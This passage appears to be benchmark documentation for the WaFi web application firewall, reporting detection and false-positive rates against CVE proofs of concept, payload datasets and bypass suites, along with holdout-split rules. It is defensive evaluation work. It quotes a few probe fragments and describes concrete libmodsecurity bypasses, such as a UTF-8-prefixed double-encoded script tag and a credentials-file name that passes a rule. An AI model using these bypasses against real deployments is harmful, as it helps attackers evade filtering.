| `other` | 67 | 41 | 16.4% | 0.0% | 0.0% | 16.4% |
| `graphql` | 66 | 5 | 0.0% | 0.0% | 48.5% | 48.5% |
| `forged_credential` | 59 | 39 | 3.4% | 0.0% | 78.0% | 78.0% |
| `exposed_resource` | 58 | 37 | 20.7% | 0.0% | 0.0% | 20.7% |
| `idor_bola` | 42 | 22 | 0.0% | 0.0% | 73.8% | 73.8% |
| `injection` | 40 | 22 | 40.0% | 0.0% | 0.0% | 40.0% |
| `routing_desync` | 32 | 17 | 3.1% | 0.0% → 6.2% | 71.9% | 71.9% |
| `rate_quantity` | 22 | 13 | 0.0% | 0.0% | 0.0% | 0.0% |
| `open_redirect` | 9 | 8 | 88.9% | 0.0% | 0.0% | 88.9% |
| `ssrf` | 9 | 4 | 33.3% | 0.0% → 22.2% | 22.2% | 33.3% |
| **all** | 1,625 | 965 | 12.1% | 0.0% → 0.7% | 36.9% → 37.2% | 45.5% → 45.8% |

**What is out of reach of the API protection, and why.** Data exposure
(102 requests) shows only in responses, which the proofs of concept do
not have (the response checks, `writeOnly` and sensitive data, are not
measured here). Exposed files and debug endpoints (31) would be unknown
endpoints to a real contract, which rule 1 does not credit. Injection,
open redirect and SSRF are the WAF's; enumeration and brute force are
rate limits'. Flaws in public operations need the product's real schema
(a `readOnly` role) or are the application's logic.

**False positives.** On legitimate traffic the checks that need no
contract refuse nothing: 0 of 106,525 requests of `val/benign_full`, 0 of
34,217 of `val/benign_hard`, 0 of 11,043 of `val/benign_hard_api`, 0 of
186 of `eval_temporal/benign_full`. A contract learned per site from
every other request of `val/benign_full` refuses 38.08% of the rest
(19,925 of 52,329, over 2,758 sites of about 39 requests each: 15,300
unknown endpoints, 3,117 schema drift, 1,147 parameter-location
conflicts, 361 parameter values); browsing traffic of a few dozen
requests per site is the worst case for a learned contract (every new
asset path is an unknown endpoint), so this is a baseline for the
learning, not a deployment's false-positive rate. On
`val/benign_hard_api` it refuses 1.82% (99 of 5,425).

The IDOR/BOLA traversal replay (each IDOR CVE's endpoint documented, 12
object IDs requested in turn through the BOLA tracker) is caught for 10
of 10 endpoints, with no single-ID false positive.

The WAF's number in the regression check does not move: none of this
changes a WAF rule.

### Reproducing it

```bash
S=$WAFI_DATASETS_DIR/02_splits
cargo build --release -p wafi-core --example waf_verdicts --example api_cve_eval
target/release/examples/waf_verdicts --crs third_party/coreruleset \
  --eval $S/api_security/cves_api_security_temporal.jsonl.zst > waf.jsonl
target/release/examples/api_cve_eval --cves $S/api_security/cves_api_security_temporal.jsonl.zst \
  --waf waf.jsonl [--before] \
  [--benign $S/val/benign_full.jsonl.zst --benign $S/val/benign_hard_api.jsonl.zst]
```

On an 8-vCPU machine the CVE part takes well under a second, and
`--benign` with `val/benign_full` about 3 s more (one thread). `API_CVE_EVAL_DEBUG=1` prints each refusal
under the product's contract with its reason.

## The detection regression check

`scripts/waf/regression.sh` checks that a change does not make the
gateway's WAF worse at its job: it runs the default WAF over
wafi-datasets' validation slices, computes how many attacks it refuses
(TPR) and how many legitimate requests (FPR), and compares them with the
numbers committed in `scripts/waf/baseline.json`. It fails when detection
falls, or false positives rise, by more than a stated tolerance. Run it
before committing a change to the rules (`crates/wafi-core/waf/`, the
CRS), the tuning the gateway generates
(`crates/wafi-core/src/security/waf_tuning.rs`), the WAF engine
(`wafi-modsec`, `wafi-inspect`) or the semantic engine; it is also meant
for the daily run on the build VM.

```mermaid
flowchart LR
  data["wafi-datasets slices<br/>checked against manifest.json<br/>and the baseline's checksums"] --> run["waf_verdicts example:<br/>the gateway's rule assembly,<br/>one proxy site, default policy"]
  run --> lines["one line per request:<br/>refused or not, which rules"]
  lines --> rates["regression.py:<br/>TPR and FPR per slice"]
  rates --> cmp{"within tolerance of<br/>baseline.json?"}
  cmp -->|yes| ok["exit 0"]
  cmp -->|no| fail["exit 1, the metric marked REGRESSION"]
```

### What it runs

The measurement is the `waf_verdicts` example of `wafi-core`
(`crates/wafi-core/examples/waf_verdicts.rs`). It does not copy the
gateway's rule set; it builds it with the gateway's own code:
- a gateway configuration with one reverse-proxy site and `[waf] crs`
  pointing at `third_party/coreruleset`, and no security policy file, so
  the policy's defaults apply: the CRS and the semantic rules both in
  `block` (the site's overall `waf.mode`, `detect` by default, decides
  whether a verdict refuses the request or is only recorded; it does not
  change the verdict);
- the tuning the gateway generates from them (`waf_tuning::render`: the
  site's preset with the widened method and content-type lists), loaded
  with `Waf::load` in the gateway's order (engine settings, CRS setup,
  tuning, `crs-semantic.conf`, the CRS rules with `semantic.conf` before
  REQUEST-949);
- each request judged by `Waf::check_body` with the site as its scope
  and its body decoded from its `Content-Encoding`, as the proxy does (a
  body the gateway cannot decode, such as a truncated gzip stream, is
  refused as the proxy refuses it, rule `content_coding`). A request counts as refused when the WAF returns a
  verdict: what a site whose `waf.mode` is `block` refuses.

Two things differ from a live gateway, on purpose. The site's body limit
is raised to 64 MiB, so that every body of the slices (the largest is
53 MB) is judged by the rules rather than refused for its size (the
default limit, 1 MiB, would refuse 90 of `val`'s legitimate requests).
And a header that is not valid HTTP (a malformed record, such as a body
line recorded as a header) is left out rather than refused by the HTTP
parser; the run counts such requests (315 attack requests of v2.1's
`val`).

The benign slices also hold OWASP ZAP's external-redirect probes (a
quoted `Refresh` redirect to a numbered host under owasp.org), which are
attacks: `regression.py` leaves them out of the false-positive rates and
prints how many (its `RELABELLED`). wafi-datasets v3.3 removed them from
its benign values; the v2.1 request splits still carry them.

| Metric | Slices | Gated |
| --- | --- | --- |
| TPR: all, and per construct grade (`strong_construct`, `minimal_probe`) | `val/attacks_in_scope`, `eval_temporal/attacks_in_scope` | yes |
| TPR | `api_security/cves_api_security_temporal` | yes |
| FPR | `val/benign_hard`, and per subtype (`api`, `cookies`, `prose`); `val/benign_full`; `eval_temporal/benign_full` | yes |
| TPR or FPR per source (`wamm`, `openappsec_legit`, ...) | every slice | no: printed when it changed, to show where a change comes from |

`locked_holdout` is never read, and `train` is not used (see the
[holdout rule](#holdout-rule)). A slice can mix splits: each record
carries the split the dataset assigns it (`eval_split`), and
`api_security/cves_api_security` holds 944 `locked_holdout` records
beside 681 `eval_temporal` ones (its 2025–2026 CVEs). So the check reads
`cves_api_security_temporal`, which is exactly those 681, and never
downloads or opens `cves_api_security`. As a guard, `waf_verdicts` writes
each record's `eval_split` on its line and `regression.py` stops (exit
2) on a `locked_holdout` one, so a slice that gains holdout records in a
later snapshot cannot be measured by mistake. Until 2026-12-30 the check
gated `cves_api_security` whole, so those 944 records were measured (as
totals, by every run); they are recorded in
[`locked-holdout-uses.log`](locked-holdout-uses.log). `waf_verdicts`
itself also stops on a holdout file or record unless `--totals
locked_holdout` passes it `--holdout` (the [holdout rule](#holdout-rule)).
The same script measures a release's `locked_holdout` numbers with
`--totals locked_holdout` (below), which compares nothing and keeps only
totals.

### Tolerance and determinism

The measurement is deterministic: the same build and data give the same
verdict on every request. This was checked when the baseline was made:
the per-request verdicts were identical at 48 and at 7 threads, and on the
build VM and the development machine. So a metric that moves was moved by
a change in the code, the rules or the tuning, never by noise, and the
tolerance is not a noise margin. It lets small intended changes through
(a fix that trades a few detections for fewer false positives) and stops
larger ones until someone looks at them and updates the baseline.

The tolerances are in `baseline.json`:
- `tpr`: 0.3 percentage points (a TPR may fall by at most that much);
- `fpr`: 0.1 points (an FPR may rise by at most that much);
- `min_requests`: 2. A change of two requests or fewer always passes, so
  small slices are not stopped by one request (one request is 0.54
  points of `eval_temporal/benign_full`'s 186);
- `overrides`: a tolerance for one metric by name (none yet).

A metric that improves by more than its tolerance passes, marked "better:
update the baseline", so that the baseline keeps up with the gains.

The check refuses to compare other data: before measuring it compares
each slice's SHA-256 (from the splits' `manifest.json`) with the
baseline's and stops if they differ (another snapshot), as rates on other
data say nothing about the code.

### Running it

```bash
scripts/waf/regression.sh --fetch                # downloads the data, builds waf_verdicts, checks
export WAFI_DATASETS_DIR=~/wafi-datasets-v2      # or data already there (see "Splits")
scripts/waf/regression.sh                        # builds waf_verdicts with cargo, then checks
scripts/waf/regression.sh --bin <path>/waf_verdicts   # with a binary built elsewhere
scripts/waf/regression.sh --fetch --totals val   # one split's totals, compared with nothing
```

`--totals <split>` measures that split's `attacks_in_scope` (TPR),
`benign_hard` and `benign_full` (FPR) slices, at the baseline's dataset
revision, and prints a Markdown table of requests, refused and rate per
metric (with the TPR per construct grade and the hard-benign FPR per
subtype), without comparing it with anything. The per-request lines go to
a temporary directory (or `--out`) and are deleted at the end: only the
totals remain. The release workflow runs it once per release on
`locked_holdout`, which needs a clean, committed tree; the
[holdout rule](#holdout-rule) says why.

`--fetch` downloads only the slices the check reads (about 290 MB, almost
all of it `val/benign_full`), the splits' `manifest.json` and the
snapshot's lock file, over HTTPS from the public Hugging Face dataset
`huangyingting/wafi-datasets`, at the revision the baseline was measured
on: `baseline.json` records it (`dataset.hf_revision`, a commit of the
dataset repository, so the files cannot change under it). They go to
`WAFI_DATASETS_DIR`, or `~/.cache/wafi-datasets/<revision>` when it is
not set; a file already there with the right SHA-256 is not downloaded
again, so a cache keyed on the revision makes later runs offline. Each
file is then checked against the manifest and the baseline as always.
It needs `curl`, `zstd` and Python 3 (standard library only).

On the development machine, build the example on a build machine and
fetch it, then run with `--bin`:

```bash
scripts/dev/machine run --class build --results bin -- bash -c \
  'cargo build --release -p wafi-core --example waf_verdicts && mkdir -p bin && cp "$CARGO_TARGET_DIR/release/examples/waf_verdicts" bin/'
scripts/dev/machine fetch <job id>    # bin/waf_verdicts, under ~/wafi-work/machines/<job id>/
```

Or run the whole check there: `scripts/dev/machine run --class build
--results waf-regression -- scripts/waf/regression.sh --fetch --out
waf-regression`.

| Exit status | Meaning |
| --- | --- |
| 0 | every gated metric within tolerance (or `--update` wrote the baseline) |
| 1 | a regression: at least one metric is marked REGRESSION |
| 2 | the data differ from the baseline's, or an error (a slice missing, a checksum wrong, a build failure) |

The per-request lines and `metrics.json` go to
`~/wafi-work/reports/waf-regression/<date>-<commit>/` (`--out` changes
it); comparing two runs' lines shows which requests changed. The last
line printed is `result: within tolerance`, `result: REGRESSION` or, with
`--update`, `result: baseline`.

| Where | Measurement | Building `waf_verdicts` from nothing |
| --- | ---: | ---: |
| Build VM, 48 threads | about 25 s (11 s with the data in the page cache) | about 5 min |
| Build VM limited to 4 cores (`taskset -c 0-3`, `--threads 4`) | about 75 s | 5.7 min (release profile: thin LTO, one codegen unit); 3.7 min with `CARGO_PROFILE_RELEASE_LTO=false CARGO_PROFILE_RELEASE_CODEGEN_UNITS=16` |
| 8-vCPU development machine | 30 s to a minute, depending on what else runs there | (built on the build VM) |

The faster build profile gives the same verdict on every request (it was
compared request by request); a 4-vCPU CI runner, slower per core than
the build VM, should take a few minutes more than the 4-core row.

**Adopting a new snapshot.** `scripts/waf/regression.sh --fetch
--revision <commit of the dataset repository> --update` downloads the
new snapshot, measures it and writes the baseline with its revision and
checksums; commit `baseline.json` on its own, saying which snapshot it
is.

**Changing detection on purpose.** Make the change, run the check, and
read what moved (the per-source lines say where). If the change is
intended, rewrite the baseline with `scripts/waf/regression.sh --update`
and commit `scripts/waf/baseline.json` in the same commit as the change,
saying in the message what moved and why. A new snapshot of
wafi-datasets is adopted the same way (below, in a commit of its own),
and so is a new CRS version (the baseline records
the CRS version and the check prints a note when it differs).

### The current baseline (2026-12-31)

CRS 4.32.0, snapshot `20261230_v2.1` (salt `wafi-split-v2`). Every source
is counted (`crs_regression` too). The dataset's v3.x releases publish values
only: the request slices at its `v3.4-r2` tag are these v2.1 files, so the
baseline stays on them. They still label as benign the ZAP refresh-redirect
probes that v3.3 removed from the values; the check leaves them out
([What it runs](#what-it-runs), #198).

The rates of the first baseline on v2.1 (`9ad67c6`; the API security CVEs
as their non-holdout part, `22f6588`) are in brackets; the changes are
the false-positive fixes, the
shell analyser's reading of command substitutions after a quote breakout,
both described in
[Where the default's false positives on v2.1 came from](#where-the-defaults-false-positives-on-v21-came-from-and-what-was-fixed),
and the SQL analyser's reading of a delay subquery glued to a quote (the
same section, the scanner's probe); the last changes
are the unparsed-body and white space fixes (`1f1dc317`) and the 705
ZAP probes left out of the benign rates.

| Slice | `n` | Metric | Rate |
| --- | ---: | --- | ---: |
| `val/attacks_in_scope` | 30,889 | TPR | 93.104% (92.816%) |
| | 28,861 | `strong_construct` | 96.580% (96.282%) |
| | 2,028 | `minimal_probe` | 43.639% (43.491%) |
| `val/benign_hard` | 33,869 | FPR | 0.841% (1.017%) |
| | 11,043 | `api` | 0.706% (0.688%) |
| | 18,956 | `cookies` | 0.564% (0.554%) |
| | 3,870 | `prose` | 2.584% (3.960%) |
| `val/benign_full` | 106,168 | FPR | 1.412% (1.498%) |
| `eval_temporal/attacks_in_scope` | 1,007 | TPR | 77.855% (77.259%) |
| | 735 | `strong_construct` | 94.014% (93.333%) |
| | 272 | `minimal_probe` | 34.191% (33.824%) |
| `eval_temporal/benign_full` | 186 | FPR | 24.731% (60.215%) |
| `api_security/cves_api_security_temporal` | 681 | TPR | 8.664% (8.664%) |

- These are the combination's default (above) measured through the
  gateway's code. At `9ad67c6`, `combo_dump` with `combo.py conf` gave
  the same verdict on every `val` request but one (a record with a
  malformed header, which `combo_dump` passes to the engine); the
  measurement now also decodes a compressed body as the proxy does, which
  `combo_dump` does not, so the two can differ on requests with a
  `Content-Encoding`.
- `eval_temporal/benign_full` is `wafi_hard_benign` only: requests built
  to be hard, so its rate is high; it is a regression signal, not a
  deployment's FPR.
- The API security CVEs are mostly access-control flaws (missing
  authentication or authorization, object IDs of other users), requests
  that carry no attack syntax for the WAF to see; the API protection with
  the vulnerable product's contract catches 41% of the requests, and the
  WAF and it together 47%
  ([API security: what catches the API CVEs](#api-security-what-catches-the-api-cves-2026-12-30)).
  The WAF's rate is gated only as a regression signal.

## Results

The results below are grouped by axis. Each block names the date, the
build of `wafi-gateway` (a commit) and the rig hardware it was measured
on. Unless a block says otherwise, the rig is a proxy D4s_v5 (4 vCPU Xeon
Platinum 8370C) with its client and backend, and the CRS engines run CRS
4.32 at PL1 (Envoy's filter: CRS 4.14). The latest full run (2026-12-29,
build `53cf06c`) is summarised as a scorecard in
[benchmarks/proxy-results.md](proxy-results.md); where it changed
a number below, the block says so. Numbers that a later measurement
replaced are in [History](#history-superseded-results).

### WAF efficacy, CRS engines

#### E7 BlazeHTTP (2026-12-28)

[BlazeHTTP](https://github.com/chaitin/blazehttp) (Chaitin, GPL-3.0)
replays 33,877 requests recorded from real traffic: 658 attacks and 33,219
benign. `blazehttp.sh` runs it as an external tool. The v0.3.0 release
(SHA-256 `b4bda6cb…`) and source (`9f3ad0ab…`) are pinned in
`scripts/dev/install-tools.sh` (`eval`, in the machines' job image with the
other external tools of the evaluation); none of its test cases are in this
repository.

**How it is run.** The official binary finds a WAF's block status from one
probe request. That request's target holds raw `"`, `<` and `>`, which RFC
9112 and RFC 3986 do not allow, so an engine that refuses such a target
(WaFi answers 400) is then judged by 400: as published, it scores WaFi at
0.46% detection and 0% false positives, a result of the probe, not of the
WAF. Its default `Host` header, the target's IP address, also matches CRS
920350 ("Host header is a numeric IP address") on every request, which
raises every engine's false positives. The numbers below therefore come
from the pinned source with `blazehttp-eval.patch` (`-block 403`; each
sample's status printed) and `-H bench.test`. The official binary's own
results are recorded too (mode `official` in `blazehttp.jsonl`). PL4 is the
`-pl4` variant: paranoia level 4 with the CRS's default threshold (5).

| Engine | PL1 detection | PL1 false positives | PL1 accuracy | PL4 detection | PL4 false positives | PL4 accuracy | ms a request, PL1 / PL4 |
| --- | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| WaFi | 78.42% | 15.09% | 84.78% | 95.14% | 49.18% | 51.68% | 10.8 / 16.2 |
| nginx + ModSecurity 3.0.12 | 78.42% | 14.99% | 84.88% | 95.29% | 49.34% | 51.52% | 60.0 / 103 |
| Caddy + Coraza 3.8 | 80.70% | 15.11% | 84.81% | 94.38% | 45.61% | 55.17% | 166 / 343 |
| Envoy + Coraza (WASM, CRS 4.14) | 77.51% | 16.58% | 83.31% | 96.81% | 71.51% | 29.82% | 82 / 110 |

Later runs agree: with the request body checks (2026-12-28, four-rig run)
WaFi blocked 78.12% of attacks and 15.05% of benign requests; on
2026-12-29 (`53cf06c`) 78.27% and 15.06%.

Detection and false positives follow the rules, not the engine: WaFi and
ModSecurity agree within 0.2 points at both levels, while WaFi answers each
request 5.5 to 6 times faster. The false positives are the CRS's: the
benign set holds real traffic that the CRS refuses as it ships. At PL1, the
rules behind the benign requests refused (matches counted across them;
WaFi from its log, ModSecurity from nginx's error log at info level):

| Rule | WaFi | ModSecurity | What it checks |
| --- | ---: | ---: | --- |
| 920420 | 3,635 | 3,634 | request content type not in the allowed list |
| 921150 | 1,737 | – | CR or LF in argument names |
| 920180 | 171 | 1,314 | POST without Content-Length or Transfer-Encoding |
| 942550 | 749 | 479 | JSON-based SQL injection |
| 920250 | 606 | – | UTF-8 encoding abuse |
| 943110 | 476 | 471 | session fixation |
| 920450 | 231 | 231 | restricted header |

(The rule counts differ where the engines read a request differently, for
921150, 920180 and 920250, although the totals refused are within 1%.)

**External reference: Chaitin's own published measurement.** From
BlazeHTTP's README (their environment, their versions, an earlier sample
set of 33,669 requests: 575 attacks, 33,094 benign); not measured here:

| | Cloudflare (free) | ModSecurity PL1 | ModSecurity PL4 | SafeLine (free, balanced) | SafeLine (free, strict) |
| --- | ---: | ---: | ---: | ---: | ---: |
| detection | 10.70% | 69.74% | 94.61% | 71.65% | 76.17% |
| false positives | 0.07% | 17.58% | 52.46% | 0.07% | 0.22% |
| accuracy | 98.40% | 82.20% | 48.34% | 99.45% | 99.38% |
| average time | 288.96 ms | 31.15 ms | 28.89 ms | 70.05 ms | 64.34 ms |

#### E9 attack datasets and E10 CVE proofs of concept (2026-12-28)

`datasets.sh` fetches the data at run time into
`~/wafi-work/testdata/evalx` (nothing is committed), checks each file's
SHA-256, builds seeded request sets with `attackset.py` and replays them
raw over TLS (`Host: bench.test`), judging by status: 403 blocked; 400,
405, 411, 413, 414, 431, 501 and 505 refused. Both count as stopped, and as
a false positive for a benign request.

| Source | Pinned | Licence | Used |
| --- | --- | --- | --- |
| [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) | commit `22a2a5f0` | MIT | SQL, XSS, path traversal, command, template, XXE, NoSQL and LDAP injection lists |
| [SecLists](https://github.com/danielmiessler/SecLists) | commit `9d4bac77` | MIT | the Fuzzing lists of the same classes |
| CSIC 2010 HTTP dataset (Spanish National Research Council), from the [msudol mirror](https://github.com/msudol/Web-Application-Attack-Datasets) | commit `424c6e1c`, test files by SHA-256 | the dataset's own terms (mirror GPL-3.0) | normal and anomalous test requests |
| CVE PoCs | written in `attackset.py` from the public advisories | | 35 request-level PoCs of 23 CVEs, 6 benign look-alikes |

E9 payloads: up to 300 unique payloads per class (seed 7), each placed in
a query argument, a form field, a JSON member and, where printable, a
`Referer` query; XXE goes in an XML body: 5,548 requests. CSIC: 3,000
normal and 3,000 anomalous requests (seed 7). Engines: each one's
benchmark WAF and the `-pl4` variants of WaFi and nginx.

| Attacks stopped, PL1 | WaFi | nginx + ModSecurity 3.0.12 | Caddy + Coraza 3.8 | Envoy + Coraza (WASM) |
| --- | ---: | ---: | ---: | ---: |
| payloads, all | 58.3% | 57.9% | 58.3% | 53.4% |
| in a query, form or JSON value | 70.8–70.9% | 70.4% | 70.8–70.9% | 68.8–68.9% |
| in a header | 24.2% | 24.0% | 24.2% | 6.0% |
| XXE in an XML body | 9.8% | 9.8% | 9.8% | 61.8% |
| CSIC anomalous | 35.5% | 35.5% | 35.5% | 28.8% |
| CSIC normal blocked (false positives) | 4.8% | 4.8% | 4.8% | 0% |
| CVE PoCs (of 35) | 32 | 32 | 32 | 28 |
| benign look-alikes blocked (of 6) | 1 | 1 | 1 | 1 |

With the request body checks (the four-rig run of 2026-12-28), WaFi and
Caddy stopped 59.8% of the payloads and 89.2% of the XML ones, nginx 58.9%
and 63.7% (benchmarks/proxy-results.md).

At PL4, WaFi and nginx stop 87.4% and 87.3% of the payloads and every
anomalous CSIC request, but they also block every normal one: the CRS at
PL4 does not fit that application untuned.

- Request by request, WaFi stops everything ModSecurity stops. The 20
  payloads only WaFi stops are path traversal and XSS that nginx's
  libmodsecurity 3.0.12 (Ubuntu's) passes. CSIC and the CVE PoCs get
  identical verdicts.
- Envoy's lead on XXE comes from refusals: its WASM filter answers 400 to
  54 of the 102 XML bodies (and 403 to 9); the other engines parse them,
  and the rules at PL1 block 10. Headers are where the CRS at PL1 looks
  least (24%), and Envoy's older CRS less still.
- The three PoCs every CRS engine passes at PL1 are Drupalgeddon2
  (CVE-2018-7600), ProxyShell (CVE-2021-34473) and F5 iControl
  (CVE-2022-1388). Azure's DRS covers them with dedicated rules; no CRS
  rule matched them at PL1.
- WaFi's CVE pack and native detectors (#117, 2026-12-31) stop those three
  too: 35 of 35, 0 of 6 look-alikes (in process, `waf_verdicts`; 32 of 35
  just before). Its rules 210030-210033 were written for these three CVEs, so
  E10 no longer measures them independently.

#### E11 the CRS as shipped against tuned for APIs (2026-12-28)

`tuned.sh` adds a `-tuned` variant of WaFi's and nginx's benchmark WAF: one
`SecAction` before `crs-setup.conf` that allows `PUT`, `PATCH` and `DELETE`
and, besides the CRS's default content types (which already take every
`application/*+json`), `text/plain`, `application/x-ndjson` and
`application/graphql`. The profile was fixed from the CRS's documented
settings before the run, not fitted to the test sets' false positives;
`application/octet-stream` stays refused, since its bodies go unparsed.

| BlazeHTTP | WaFi default | WaFi tuned | nginx default | nginx tuned |
| --- | ---: | ---: | ---: | ---: |
| attacks blocked | 78.42% | 74.47% | 78.42% | 74.32% |
| benign blocked | 15.09% | 11.18% | 14.99% | 8.29% |
| accuracy | 84.78% | 88.54% | 84.88% | 91.37% |

GoTestWAF scores do not move (WaFi 63.96, nginx 63.88): its sets use the
methods and content types the CRS allows by default.

- About 4 points of the default detection came from refusing the method or
  content type (911100, 920420), not from recognising the attack: tuning
  removes it on both engines alike.
- **Where WaFi trails:** tuned, WaFi blocks 971 benign requests that nginx
  passes (nginx blocks 11 that WaFi passes). 926 of them are bodies of a
  type with no body processor (918 `text/plain`, 8 `application/x-ndjson`):
  browser beacons and telemetry (analytics, Sentry envelopes, Bing). WaFi
  still parses such a body into `ARGS` (`process_request_body` in
  `wafi-modsec`): a fail-closed choice, so an attack in it is inspected,
  where libmodsecurity leaves `ARGS` empty and only the rules that read
  `REQUEST_BODY` see it. The cost shows once those types are allowed:
  921150 (CR or LF in an argument name) matched 1,737 times on WaFi and
  never on nginx. With the CRS as shipped, 920420 refuses those bodies
  first on both engines, so the default numbers agree. The other 45 (30
  JSON bodies, 15 GET or HEAD requests) are smaller differences, such as
  942550 (JSON-based SQL injection: 749 matches against 479).
- **Follow-up (`SecRequestBodyUnknownArgs`, added after this run).** `Off`
  gives libmodsecurity v3's handling of those bodies; E11 now also runs it
  as `wafi-tunedv3`. Replaying the 33,219 benign samples through the engine
  with the tuned profile (`wafi-modsec`, same CRS 4.32) reproduces the
  rig's 11.19% with `On` and gives **8.40% with `Off`**, against nginx's
  8.29%. The extra 942550 matches came from JSON sent as `text/plain`
  (beacons): with `Off` no sample differs on it. Sample by sample against
  nginx's statuses from the rig run, the rest is not WaFi being stricter by
  accident:

  | WaFi blocks, nginx passes (47) | |
  | --- | ---: |
  | nginx refused the request line as too long (414), not judged by its WAF | 12 |
  | bodies over `SecRequestBodyNoFilesLimit`, which v3 passes uninspected (WaFi refuses them, see waf/feature-parity.md) | 8 |
  | rule matches libmodsecurity misses (two defects below, confirmed on nginx with the samples' text) | 27 |
  | **nginx blocks, WaFi passes (10)**: libinjection XSS false positives in v3's copy (URLs with `one-to-one`, `oneway-`) | 10 |

  The two libmodsecurity v3.0.12 (Ubuntu's nginx connector) defects,
  reproduced on a rig with single requests (listed in
  docs/security/findings.md, "Third-party defects seen"):
  - **`@pmFromFile` misses a phrase after a partial match.** CRS 930120's
    `lfi-os-files.data` lists `.credentials`; `?q=x.credentials`,
    `c.credentials`, `g.credentials` and `ab.credentials` are blocked, but
    `?q=config.credentials` passes (the list also holds `.config/` and
    `.config.local.php`, which suggests a failure-link defect in its
    Aho-Corasick). 23 benign JSON beacons with
    `"config.credentials":"include"` are blocked by WaFi (correctly, by the
    rule's text) and not by nginx. The same gap passes an attack: a path
    ending in `config.credentials`.
  - **A value with multi-byte UTF-8 before a doubly encoded `<script`
    passes 941100/941160.** `param=...一课...%2522binary%253Cscript%2522...`
    passes; the same value from the UTF-8 sequence's end on is blocked
    (bisected on the start offset). Likely `t:utf8toUnicode` cutting the
    value short. 4 samples.
- **Follow-up (JSON sniffing, 2026-12-30).** Most of those bodies are one
  JSON document (beacons, CSP reports, Akamai's `sensor_data`). With
  `SecRequestBodyUnknownArgs On`, a body of no processor's type that is
  one strict JSON document is now read as JSON (`json.` names; with no
  media type, also each string's form arguments, since Rack reads such a
  POST as a form); anything else is still a form
  (`RequestData::parse_unknown_body`; docs/waf/feature-parity.md has the
  security analysis). On the retired Dev slices of the semantic corpus
  (`semantic_ab.py`, against the parent commit):

  | | before | after |
  | --- | ---: | ---: |
  | `semantic.conf`, `benign_hard` refused | 1,368 (0.502%) | 813 (0.298%) |
  | `semantic.conf`, `benign_full` refused | 3,059 (0.349%) | 2,500 (0.285%) |
  | `semantic.conf`, `attacks_in_scope` refused | 151,625 | 151,627 |
  | CRS PL1 with the `-tuned` profile, `benign_hard` refused | 99,458 (36.52%) | 92,920 (34.12%) |

  Under the CRS, 942550 matched 17,336 requests instead of 22,625, and
  7,194 are no longer refused; 656 `text/plain` JSON bodies are refused
  that were not (942100 and 943110 on JSON-decoded values, as they would be
  if sent as `application/json`). No attack passes that was refused; two
  more are refused (a path in a JSON body with no Content-Type). Adding
  each string's form arguments under a declared type too was measured and
  kept 1,328 of the 1,368 semantic refusals: the form fragments of
  `sensor_data`, more than the JSON syntax, are what the rules took for
  attacks.

#### E13 nemesida waf-bypass (2026-12-28)

nemesida-waf/waf-bypass `887f2f9`: 6,810 attack tests (a payload in one
zone, with the tool's encodings) in 17 categories and 19 tests of its
false-positive set; blocked means 403. Engines with the request body checks
(`-rec`; Envoy: Coraza's recommended configuration, CRS 4.14); CRS at PL1.
wafi-gateway `4979720`. These are the clean rerun's numbers (a first run
fell in a window when orphaned scripts switched engines, and was
discarded).

| attack tests let through | WaFi | nginx + ModSecurity | Caddy + Coraza | Envoy + Coraza |
| --- | ---: | ---: | ---: | ---: |
| XSS (5,095) | **1,179** | 1,185 | **1,179** | 1,908 |
| SQLi (290) | **122** | **122** | **122** | 156 |
| RCE (300) | **115** | 117 | **115** | 152 |
| SSTI (211) | **80** | **80** | **80** | 122 |
| SSRF (164) | **57** | **57** | **57** | 82 |
| LFI (150) | **51** | 53 | **51** | 70 |
| CM (cookie manipulation, 135) | **27** | **27** | **27** | 29 |
| NoSQLi (106) | **14** | **14** | **14** | 29 |
| LDAP (84) | **22** | **22** | **22** | 45 |
| SSI, RFI, OR, API, GraphQL, MFD, Misc, UWA (275) | **95** | **95** | 99 | 133 |
| **all (6,810)** | **1,762 (25.9%)** | 1,772 (26.0%) | 1,766 (25.9%) | 2,726 (40.0%) |
| false-positive set blocked (of 19) | 9 | 9 | 9 | **5** |
| other answers (400: two API and one multipart body) | 3 | 3 | 3 | 76 |

- With one rule set, the three CRS 4.32 engines are within 10 tests of
  each other; WaFi lets through the fewest. Envoy's filter, with CRS 4.14,
  lets through 954 more, and refuses 75 of the cookie tests with 400.
- About a quarter of the tool's attacks pass the CRS at PL1 on every
  engine: its XSS set is mostly event handlers and encodings PL1 leaves to
  libinjection; its SSTI, SSRF and RCE sets contain fragments (`{{7*7}}`,
  internal URLs) PL1 does not score. Its false-positive set (19 benign
  requests) is blocked 9 times by every CRS 4.32 engine.

#### E14 WAFFLED parsing discrepancies (2026-12-28)

WAFFLED's database: 32 requests that passed at least one WAF in the
paper's tests (10 JSON, 15 multipart, 7 XML) and 4 plain "detectable"
controls, each sent to every framework that takes its kind (217 and 28
request-framework pairs). A bypass is a request a framework answered with
the attack payload in a parsed field. wafi-gateway `4979720`.

| | requests parsed with the payload, of 32 | pairs, of 217 | controls parsed, of 4 |
| --- | ---: | ---: | ---: |
| no WAF, straight to each framework | 29 | 86 | 4 |
| no WAF, through the backend's router | 29 | 92 | 4 |
| WaFi (benchmark rules) | 12 | 33 | 0 |
| nginx + ModSecurity (benchmark rules) | 8 | 21 | 0 |
| Caddy + Coraza (benchmark rules) | 8 | 29 | 0 |
| Envoy + Coraza (Coraza's recommended configuration, CRS 4.14) | **0** | **0** | 0 |
| WaFi + the recommended body checks | **0** | **0** | 0 |
| nginx + the recommended body checks | 4 | 17 | 0 |
| Caddy + the recommended body checks | **0** | **0** | 0 |

- **The body-error rules decide it.** Every request that passed a CRS
  engine was one its body parser could not read (REQBODY_ERROR), so no
  argument was inspected. The benchmark rules (`waf.conf.in` at the time)
  took ModSecurity's recommended engine settings but not its request body
  checks (200002 body error, 200003 multipart strict errors, 200004
  unmatched boundary). With them (the `-rec` variants, and `waf.conf.in`
  since), WaFi and Caddy refuse every such request; Envoy's filter loads
  Coraza's recommended configuration, which has them, hence its 0. The
  gateway's shipped `crates/wafi-core/waf/engine.conf` has them too. nginx
  still passes 4: the XML requests with a DOCTYPE of internal entities,
  which libxml2 parses (no body error) and whose payload in an element no
  PL1 rule matched.
- **Without those checks WaFi trailed nginx by 4 requests**: multipart
  parts with a NUL byte in a part header line, which WaFi's multipart
  parser dropped (REQBODY_ERROR) while libmodsecurity, Flask, FastAPI,
  Laravel, Spring Boot and Express read the part. This was recorded and
  fixed as a security finding (docs/security/findings.md, the WAFFLED body
  parser finding).
